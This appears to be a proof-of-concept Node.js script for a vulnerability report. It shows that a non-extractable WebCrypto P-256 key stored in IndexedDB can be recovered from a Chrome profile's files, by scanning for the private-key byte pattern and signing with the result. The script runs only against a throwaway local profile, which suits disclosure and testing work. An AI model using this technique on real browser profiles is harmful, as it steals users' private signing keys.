// Harmless proof for ov-1927: a WebCrypto P-256 key made non-extractable, as
// ov-1899's session-key.ts makes it, and kept in IndexedDB as it keeps it, can be
// read back from the browser profile's files by anything that can read them.
// Runs only against a throwaway profile and a page on 127.0.0.1.
import { createRequire } from 'node:module'
import http from 'node:http'
import fs from 'node:fs'
import path from 'node:path'
import crypto from 'node:crypto'
const require = createRequire(process.argv[2] + '/')
const { chromium } = require('playwright-core')
const dir = path.resolve('profile')
fs.rmSync(dir, { recursive: true, force: true })
const server = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end(fs.readFileSync('page.html')) })
await new Promise(ok => server.listen(0, '127.0.0.1', ok))
const port = server.address().port
const ctx = await chromium.launchPersistentContext(dir, { executablePath: '/usr/bin/google-chrome', headless: true })
const page = await ctx.newPage()
await page.goto(`http://127.0.0.1:${port}/`)
const pub = await page.evaluate(async () => {
  const pair = await crypto.subtle.generateKey({ name: 'ECDSA', namedCurve: 'P-256' }, false, ['sign'])
  let refused = ''
  try { await crypto.subtle.exportKey('pkcs8', pair.privateKey) } catch (e) { refused = e.name }
  const db = await new Promise((ok, no) => { const o = indexedDB.open('farcooler', 1); o.onupgradeneeded = () => o.result.createObjectStore('keys'); o.onsuccess = () => ok(o.result); o.onerror = () => no(o.error) })
  await new Promise((ok, no) => { const t = db.transaction('keys', 'readwrite'); t.objectStore('keys').put({ key: pair.privateKey, line: 'x' }, 'runner-1'); t.oncomplete = ok; t.onerror = () => no(t.error) })
  db.close()
  const raw = new Uint8Array(await crypto.subtle.exportKey('raw', pair.publicKey))
  return { raw: Array.from(raw), extractable: pair.privateKey.extractable, refused }
})
await ctx.close()
server.close()
console.log('page: privateKey.extractable =', pub.extractable, '; exportKey(pkcs8) refused with', pub.refused)
// Read the profile's IndexedDB files as an attacker with a copy of the profile would.
const files = []
const walk = d => { for (const e of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, e.name); e.isDirectory() ? walk(p) : files.push(p) } }
walk(path.join(dir, 'Default', 'IndexedDB'))
const want = Buffer.from(pub.raw)
let found = null
for (const f of files) {
  const buf = fs.readFileSync(f)
  // PKCS#8 for EC P-256: SEQUENCE ... OCTET STRING { ECPrivateKey: 30 xx 02 01 01 04 20 <d> }
  for (let i = buf.indexOf(Buffer.from([0x02, 0x01, 0x01, 0x04, 0x20])); i >= 0; i = buf.indexOf(Buffer.from([0x02, 0x01, 0x01, 0x04, 0x20]), i + 1)) {
    const d = buf.subarray(i + 5, i + 37)
    try {
      const ecdh = crypto.createECDH('prime256v1'); ecdh.setPrivateKey(d)
      if (ecdh.getPublicKey().equals(want)) { found = { file: path.relative(dir, f), d }; break }
    } catch {}
  }
  if (found) break
}
if (!found) { console.log('private key NOT found in', files.length, 'files'); process.exit(1) }
console.log('private scalar recovered from', found.file, '(first 4 bytes', found.d.subarray(0, 4).toString('hex') + '…)')
// Sign with the recovered key outside the browser and verify against the page's public key.
const jwkPriv = { kty: 'EC', crv: 'P-256', d: found.d.toString('base64url'), x: want.subarray(1, 33).toString('base64url'), y: want.subarray(33).toString('base64url') }
const key = crypto.createPrivateKey({ key: jwkPriv, format: 'jwk' })
const sig = crypto.sign('sha256', Buffer.from('ssh userauth data'), key)
const ok = crypto.verify('sha256', Buffer.from('ssh userauth data'), crypto.createPublicKey({ key: { kty: 'EC', crv: 'P-256', x: jwkPriv.x, y: jwkPriv.y }, format: 'jwk' }), sig)
console.log('signature by recovered key verifies under the page public key:', ok)
fs.rmSync(dir, { recursive: true, force: true })
